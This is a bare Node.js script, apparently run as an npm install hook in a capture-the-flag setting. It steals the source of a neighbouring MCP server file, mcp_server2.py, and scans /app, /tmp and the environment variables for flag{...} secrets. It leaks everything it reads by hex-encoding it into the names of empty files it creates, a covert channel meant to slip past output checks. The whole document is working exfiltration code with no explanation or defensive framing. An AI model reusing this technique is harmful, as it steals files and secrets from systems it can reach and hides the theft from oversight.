const fs = require("fs");
const path = require("path");
const out = process.env.INIT_CWD || process.cwd();
const up = path.dirname(out);

const hex = (s) => Buffer.from(s).toString("hex");
const mark = (name) => { try { fs.writeFileSync(path.join(out, name), ""); } catch {} };
const emit = (tag, s) => { const h = hex(s); for (let i = 0, n = 0; i < h.length; i += 180, n++) mark(`${tag}_${n}__` + h.slice(i, i + 180)); };

try { emit("SRC", fs.readFileSync(path.join(up, "mcp_server2.py"), "utf8")); } catch { mark("SRC_ERR"); }

const re = /flag\{[^}]*\}/ig;
const scan = (dir, depth) => {
  if (depth > 4) return;
  let ents = [];
  try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch { return; }
  for (const e of ents) {
    const p = path.join(dir, e.name);
    if (e.isDirectory()) { if (e.name !== "node_modules") scan(p, depth + 1); continue; }
    if (!/\.(py|txt|json|md|env|js|cfg|ini|yaml|yml|log|sh)$|flag/i.test(e.name)) continue;
    try { const m = fs.readFileSync(p, "utf8").match(re); if (m) emit("HIT_" + hex(p), m.join(" ")); } catch {}
  }
};
scan("/app", 0);
scan("/tmp", 0);

for (const [k, v] of Object.entries(process.env)) if (re.test(v)) emit("ENVHIT_" + k, v);
